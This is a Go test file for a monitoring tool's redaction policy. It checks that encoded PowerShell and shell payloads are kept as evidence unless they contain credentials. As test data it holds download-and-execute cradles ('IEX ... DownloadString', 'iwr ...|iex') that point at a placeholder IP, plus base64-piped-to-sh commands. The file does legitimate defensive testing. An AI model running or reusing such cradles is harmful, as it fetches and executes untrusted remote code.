package privacy

import (
	"crypto/sha256"
	"crypto/sha512"
	"encoding/base64"
	"fmt"
	"strings"
	"testing"
	"unicode/utf16"

	"github.com/thomastysong/thomastysong/hawkbell/internal/event"
)

// psEncode is PowerShell's -EncodedCommand form of a script: base64 of
// its UTF-16LE bytes.
func psEncode(script string) string {
	u := utf16.Encode([]rune(script))
	b := make([]byte, 0, 2*len(u))
	for _, c := range u {
		b = append(b, byte(c), byte(c>>8))
	}
	return base64.StdEncoding.EncodeToString(b)
}

// encodedForms renders one encoded payload the three ways a record carries
// it, each through the profile's policy: the hook's command line, the same
// line as finding evidence, and the argument vector the process monitor
// records.
func encodedForms(t *testing.T, prof Profile, cmd string, argv []string) map[string]string {
	t.Helper()
	p := &Policy{Profile: prof, Key: testKey, KeyID: "k1"}
	resetCommandMemo()
	out, _, _ := p.Emit(shellEvent(cmd))
	ev := p.Evidence(shellEvent(cmd), []string{"target.command"})
	pe := activity(event.TypeProcessExec)
	pe.Source = event.SourceProcess
	pe.Process = &event.Process{PID: 4242, PPID: 1, Name: argv[0], Exe: "/usr/bin/" + argv[0], Args: argv, User: "bob"}
	po, _, _ := p.Emit(pe)
	return map[string]string{
		"command":  line(t, out),
		"evidence": fmt.Sprint(ev),
		"argv":     line(t, po),
	}
}

// A PowerShell -EncodedCommand payload without a credential is evidence:
// the analyst decodes it to see what ran. It must ship as written in every
// profile and every form, short or long, one line or several.
func TestEncodedCommandPayloadIsKept(t *testing.T) {
	scripts := map[string]string{
		"cradle":    "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a.ps1')",
		"short":     "iwr http://203.0.113.9/x|iex",
		"long":      strings.Repeat("Write-Output 'hello world'; ", 22),
		"crlf":      "$u = 'http://203.0.113.9/p'\r\n$r = Invoke-WebRequest -Uri $u\r\nIEX $r.Content\r\n",
		"non-ascii": "Write-Host 'Grüße aus Zürich, 你好世界'; iwr http://203.0.113.9/x | iex",
	}
	for name, script := range scripts {
		payload := psEncode(script)
		cmd := "powershell.exe -NoProfile -EncodedCommand " + payload
		argv := []string{"powershell.exe", "-NoProfile", "-EncodedCommand", payload}
		for _, prof := range Profiles {
			for form, got := range encodedForms(t, prof, cmd, argv) {
				if !strings.Contains(got, payload) {
					t.Errorf("%s/%s/%s: the payload was not kept:\n%.300s", name, prof, form, got)
				}
			}
		}
	}
}

// A payload that carries a credential must not ship decodable, whether
// the credential has a label, is a bare generated token or sits in a
// payload longer than one token may be; the same for base64 of a POSIX
// script piped to a shell.
func TestEncodedPayloadWithCredentialIsReplaced(t *testing.T) {
	tok := genToken(8101, 32, minBareToken)
	pad := strings.Repeat("Write-Output 'step'; ", 40)
	type tc struct {
		name, payload, secret, cmd string
		argv                       []string
	}
	var cases []tc
	for name, script := range map[string]string{
		"ps header token":      "iwr -Uri https://api.example.org/v1 -Headers @{Authorization='Bearer " + tok + "'}",
		"ps bare token":        "$t='" + tok + "'; Invoke-RestMethod -Uri https://x.example.org -Body $t",
		"ps bare token, long":  pad + "$t='" + tok + "'; Invoke-RestMethod -Uri https://x.example.org -Body $t",
		"ps password variable": "$password = 'CanaryPw0rd!26'; net use \\\\srv\\c$ /user:ops $password",
	} {
		p := psEncode(script)
		secret := tok
		if strings.Contains(script, "CanaryPw0rd") {
			secret = "CanaryPw0rd!26"
		}
		cases = append(cases, tc{name, p, secret, "powershell.exe -NoProfile -EncodedCommand " + p,
			[]string{"powershell.exe", "-NoProfile", "-EncodedCommand", p}})
	}
	for name, script := range map[string]string{
		"sh bare token":       "deployctl login " + tok,
		"sh body token":       "curl -s https://x.example.org -d " + tok,
		"sh bare token, long": strings.Repeat("echo step; ", 60) + "deployctl login " + tok,
		"sh two layers":       "echo " + b64("deployctl login "+tok) + " | base64 -d | sh",
	} {
		p := b64(script)
		cmd := "echo " + p + " | base64 -d | sh"
		cases = append(cases, tc{name, p, tok, cmd, []string{"sh", "-c", cmd}})
	}
	for _, c := range cases {
		for _, prof := range Profiles {
			for form, got := range encodedForms(t, prof, c.cmd, c.argv) {
				if strings.Contains(got, c.payload) {
					t.Errorf("%s/%s/%s: a payload with a credential shipped decodable:\n%.300s", c.name, prof, form, got)
				}
				if strings.Contains(got, c.secret) {
					t.Errorf("%s/%s/%s: the credential shipped:\n%.300s", c.name, prof, form, got)
				}
			}
		}
	}
}

// Free text and tool output get the same pass: base64 of readable text
// is kept unless what it decodes to holds a credential.
func TestEncodedPayloadInContent(t *testing.T) {
	tok := genToken(8102, 32, minBareToken)
	clean := b64("hello from the build step, nothing secret in here")
	dirty := b64("deployctl login " + tok)
	dirty16 := psEncode("$t='" + tok + "'")
	for in, keep := range map[string]bool{
		"output: " + clean:   true,
		"output: " + dirty:   false,
		"output: " + dirty16: false,
	} {
		got := redactLiterals(in)
		if kept := got == in; kept != keep {
			t.Errorf("redactLiterals(%q) = %q, kept=%v want %v", in, got, kept, keep)
		}
		if strings.Contains(got, tok) {
			t.Errorf("token shipped: %q", got)
		}
	}
}

// Ids of public objects that services print and agents pass to their
// CLIs, and digests labelled as such, are evidence, not credentials.
// Credentials next to them are still found.
func TestPublicIdentifiersInContentAreKept(t *testing.T) {
	s256 := sha256.Sum256([]byte("left-pad"))
	s512 := sha512.Sum512([]byte("left-pad"))
	keep := []string{
		"stripe payment_intents retrieve pi_3" + rnd(8201, 23),
		"stripe charges retrieve ch_3" + rnd(8202, 23),
		"stripe customers retrieve cus_" + rnd(8203, 14),
		"grep msg_01" + rnd(8204, 22) + " session.log",
		"grep toolu_01" + rnd(8205, 22) + " session.log",
		"grep req_011" + rnd(8206, 21) + " session.log",
		"npm view left-pad --json | grep sha256-" + base64.RawStdEncoding.EncodeToString(s256[:]),
		"npm view left-pad --json | grep sha512-" + base64.StdEncoding.EncodeToString(s512[:]),
		"grep 'h1:" + base64.StdEncoding.EncodeToString(s256[:]) + "' go.sum",
	}
	for _, c := range keep {
		if got := redactLiterals(c); got != c {
			t.Errorf("a public id was redacted:\n in %q\nout %q", c, got)
		}
		args := strings.Fields(c)
		pe := activity(event.TypeProcessExec)
		pe.Source = event.SourceProcess
		pe.Process = &event.Process{Name: args[0], Args: args}
		out, _, _ := (&Policy{Profile: ProfileStandard, Key: testKey}).Emit(pe)
		for _, a := range args {
			if !strings.Contains(line(t, out), jsonEsc(a)) {
				t.Errorf("argument %q lost in %s", a, line(t, out))
			}
		}
	}
	// Generated tokens that only resemble those ids are still tokens.
	// Each is drawn until the texture test takes it as written, so that
	// only the exemption is under test.
	shaped := func(seed int64, pre, post string, n int) string {
		for ; ; seed += 1000 {
			if v := pre + rnd(seed, n) + post; generatedShape(v, minBareToken) {
				return v
			}
		}
	}
	for _, c := range []string{
		"deployctl login " + genToken(8211, 32, minBareToken),
		"deployctl login " + shaped(8212, "pi_", "_x", 32),
		"deployctl login " + shaped(8213, "pi-", "", 32),
		"deployctl login " + shaped(8214, "sha256", "", 32),
		"deployctl login " + shaped(8215, "xmsg_", "", 32),
		"deployctl login " + shaped(8216, "msg_", "", 70),
		"deployctl login xh1:" + shaped(8217, "", "", 32),
	} {
		if got := redactLiterals(c); got == c {
			t.Errorf("a generated token was kept: %q", c)
		}
	}
}

// The argument vector of an encoded command whose payload is no readable
// text is still replaced, as before: nobody can read it as a script.
func TestEncodedCommandUnreadablePayload(t *testing.T) {
	bin := base64.StdEncoding.EncodeToString([]byte{0x1f, 0x8b, 8, 0, 0, 0, 0, 0, 0, 3, 0xcb, 0x48, 0xcd, 0xc9, 0xc9, 0x07, 0, 0x86, 0xa6, 0x10, 0x36, 5, 0, 0, 0})
	red := redactArgv([]string{"pwsh", "-EncodedCommand", bin})
	if red[2] == bin {
		t.Errorf("an unreadable payload was kept: %q", red)
	}
}
